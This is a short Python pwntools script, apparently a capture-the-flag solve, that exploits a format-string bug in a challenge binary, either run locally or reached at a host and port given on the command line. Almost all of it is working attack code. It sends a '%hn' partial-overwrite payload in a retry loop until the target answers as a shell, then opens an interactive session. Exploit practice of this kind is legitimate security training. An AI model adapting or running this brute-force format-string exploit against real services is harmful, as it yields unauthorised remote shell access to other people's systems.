from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./chall_patched"
context.binary = exe = ELF(_path, checksec=False)
libc = ELF("./libc.so.6", checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return exe.process()

chall = conn()

def sa(rgx, _data):
    chall.sendafter(rgx, _data)

def check():
    chall.interactive()
    exit()

def main():
    global chall
    while(True):
        payload = b'%1$' + str(0x3000 - 0x10).encode() + b'c%36$hn'
        sa(b'message: ', payload)
        try:
            chall.sendline(b'echo pwned')
            if chall.recvuntil(b'pwned', timeout=2):    # only a shell answers
                break
        except EOFError:
            pass
        chall.close()
        chall = conn()
    check()

if __name__ == "__main__":
    main()
